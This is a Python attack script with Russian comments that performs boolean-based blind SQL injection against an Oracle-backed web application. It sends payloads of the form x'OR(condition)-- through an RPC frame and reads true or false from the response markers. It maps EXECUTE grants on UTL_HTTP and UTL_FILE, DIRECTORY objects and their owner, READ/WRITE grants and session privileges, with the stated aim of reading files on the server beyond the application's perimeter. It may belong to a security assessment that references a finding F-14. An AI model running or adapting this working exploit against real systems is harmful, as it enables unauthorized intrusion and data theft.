"""Права на каталоги DIRECTORY и привилегии пакетов — после того, как доказано,
что EXECUTE на UTL_HTTP/UTL_FILE действует (F-14).

Что выясняем:

  1. Кому и с каким правом выданы гранты на пакеты — читаем MIN(...) из
     ALL_TAB_PRIVS: сначала длину значения, потом символы.
  2. Кто владеет каталогами DIRECTORY и есть ли у сессии права на них:
     право READ/WRITE на каталог плюс действующий EXECUTE на UTL_FILE — это
     чтение файлов сервера, то есть выход за периметр приложения.
  3. Каталог, на который у сессии есть права, — читаем его имя, чтобы
     сопоставить с путём на сервере.

Запуск: python3 tools/grp/exec_ident6.py
"""
import json
import os
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

import pass_pipeline as pp       # noqa: E402
import rows                      # noqa: E402
from rpc import build_frame      # noqa: E402
from jdbc_src import log         # noqa: E402

FIO = 'Тест Тест Тест'
OVERHEAD = 8
MAX_PAYLOAD = 100

PROBES = [
    # --- 1. привилегия на пакетах: значение читаем, а не угадываем ---------
    ('длина привилегии на UTL_HTTP = 7 (EXECUTE)',
     "LENGTH((SELECT MIN(P.PRIVILEGE) FROM ALL_TAB_PRIVS P"
     " WHERE P.TABLE_NAME='UTL_HTTP'))=7"),
    ('привилегия на UTL_HTTP — EXECUTE',
     "(SELECT MIN(P.PRIVILEGE) FROM ALL_TAB_PRIVS P"
     " WHERE P.TABLE_NAME='UTL_HTTP')='EXECUTE'"),
    ('длина привилегии на UTL_FILE = 7 (EXECUTE)',
     "LENGTH((SELECT MIN(P.PRIVILEGE) FROM ALL_TAB_PRIVS P"
     " WHERE P.TABLE_NAME='UTL_FILE'))=7"),
    ('привилегия на UTL_FILE — EXECUTE',
     "(SELECT MIN(P.PRIVILEGE) FROM ALL_TAB_PRIVS P"
     " WHERE P.TABLE_NAME='UTL_FILE')='EXECUTE'"),
    ('длина привилегии на DBMS_UTILITY = 7 (EXECUTE)',
     "LENGTH((SELECT MIN(P.PRIVILEGE) FROM ALL_TAB_PRIVS P"
     " WHERE P.TABLE_NAME='DBMS_UTILITY'))=7"),
    # --- 2. каталоги DIRECTORY ---------------------------------------------
    ('владелец каталога DATA_PUMP_DIR — длина 15 (API_MNS_PORTAL)',
     "LENGTH((SELECT MIN(O.OWNER) FROM ALL_OBJECTS O"
     " WHERE O.OBJECT_NAME='DATA_PUMP_DIR'))=15"),
    ('владелец каталога DATA_PUMP_DIR — API_MNS_PORTAL',
     "(SELECT MIN(O.OWNER) FROM ALL_OBJECTS O"
     " WHERE O.OBJECT_NAME='DATA_PUMP_DIR')='API_MNS_PORTAL'"),
    ('владелец каталога XMLDIR — длина 15 (API_MNS_PORTAL)',
     "LENGTH((SELECT MIN(O.OWNER) FROM ALL_OBJECTS O"
     " WHERE O.OBJECT_NAME='XMLDIR'))=15"),
    ('есть ли в базе каталоги DIRECTORY',
     "EXISTS(SELECT 1 FROM ALL_OBJECTS O WHERE O.OBJECT_TYPE='DIRECTORY')"),
    ('длина имени первого каталога = 12 (DATA_PUMP_DIR)',
     "LENGTH((SELECT MIN(O.OBJECT_NAME) FROM ALL_OBJECTS O"
     " WHERE O.OBJECT_TYPE='DIRECTORY'))=12"),
    ('есть ли гранты на каталоги DIRECTORY',
     "EXISTS(SELECT 1 FROM ALL_TAB_PRIVS P WHERE P.TABLE_TYPE='DIRECTORY')"),
    ('есть ли гранты на каталоги от PUBLIC',
     "EXISTS(SELECT 1 FROM ALL_TAB_PRIVS P WHERE P.TABLE_TYPE='DIRECTORY'"
     " AND P.GRANTEE='PUBLIC')"),
    ('есть ли гранты READ на каталоги',
     "EXISTS(SELECT 1 FROM ALL_TAB_PRIVS P WHERE P.TABLE_TYPE='DIRECTORY'"
     " AND P.PRIVILEGE='READ')"),
    ('есть ли гранты WRITE на каталоги',
     "EXISTS(SELECT 1 FROM ALL_TAB_PRIVS P WHERE P.TABLE_TYPE='DIRECTORY'"
     " AND P.PRIVILEGE='WRITE')"),
    ('есть ли у сессии гранты как у получателя',
     "EXISTS(SELECT 1 FROM ALL_TAB_PRIVS P WHERE P.GRANTEE='API_MNS_PORTAL')"),
    # --- 3. что сессия может ещё (для полноты картины) --------------------
    ('привилегия CREATE JOB есть в сессии',
     "EXISTS(SELECT 1 FROM SESSION_PRIVS P WHERE P.PRIVILEGE='CREATE JOB')"),
    ('привилегия CREATE ANY DIRECTORY есть в сессии',
     "EXISTS(SELECT 1 FROM SESSION_PRIVS P WHERE P.PRIVILEGE='CREATE ANY DIRECTORY')"),
    ('привилегия CREATE ANY TABLE есть в сессии',
     "EXISTS(SELECT 1 FROM SESSION_PRIVS P WHERE P.PRIVILEGE='CREATE ANY TABLE')"),
]


def raw(cond, timeout=180):
    payload = "x'OR(%s)--" % cond
    size = len(payload.encode('utf-8'))
    if size > MAX_PAYLOAD:
        return None, 0.0, 'нагрузка %d B' % size
    started = time.time()
    try:
        st, data, _elapsed = rows.post(build_frame(FIO, payload), timeout=timeout)
    except Exception as exc:  # noqa: BLE001
        return None, round(time.time() - started, 1), str(exc)[:70]
    return data.decode('utf8', 'replace'), round(time.time() - started, 1), \
        'HTTP %d' % st


def classify(text):
    if text is None:
        return 'нет ответа'
    if '//OK[' in text:
        return 'ИСТИНА'
    if 'ActionException' in text:
        return 'ЛОЖЬ/ОШИБКА'
    if '//EX[' in text:
        return 'ОШИБКА'
    return 'непознанно'


def main():
    pp.patch_timeout()
    state = {
        'generatedAt': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()),
        'note': ('Значения читаются из словаря через MIN(...) — длина, затем '
                 'сравнение с ожидаемым. Ложь и ошибка Oracle приложение '
                 'отдаёт одинаково, поэтому «ЛОЖЬ/ОШИБКА» означает «не '
                 'совпало». Право EXECUTE на UTL_HTTP/UTL_FILE доказано '
                 'разбором вызова (CASE WHEN 1=2), поэтому наличие права на '
                 'каталог решает, читаются ли файлы сервера.'),
        'probes': [],
    }
    out = os.path.join(os.path.dirname(os.path.dirname(
        os.path.dirname(os.path.abspath(__file__)))),
        'data', 'grp', 'exec_ident6.json')

    def save():
        with open(out, 'w', encoding='utf-8') as fh:
            json.dump(state, fh, ensure_ascii=False, indent=1)

    for title, cond in PROBES:
        size = len(cond.encode('utf-8'))
        if size + OVERHEAD > MAX_PAYLOAD:
            log('%-52s условие не помещается (%d B)' % (title, size))
            state['probes'].append({'probe': title, 'result': 'не помещается'})
            save()
            continue
        text, elapsed, note = raw(cond)
        state['probes'].append({
            'probe': title,
            'result': classify(text),
            'seconds': elapsed,
            'http': note,
        })
        log('%-52s %-11s %6.1f с  %s' % (title, classify(text), elapsed, note))
        save()
    log('записано: %s' % out)


if __name__ == '__main__':
    main()
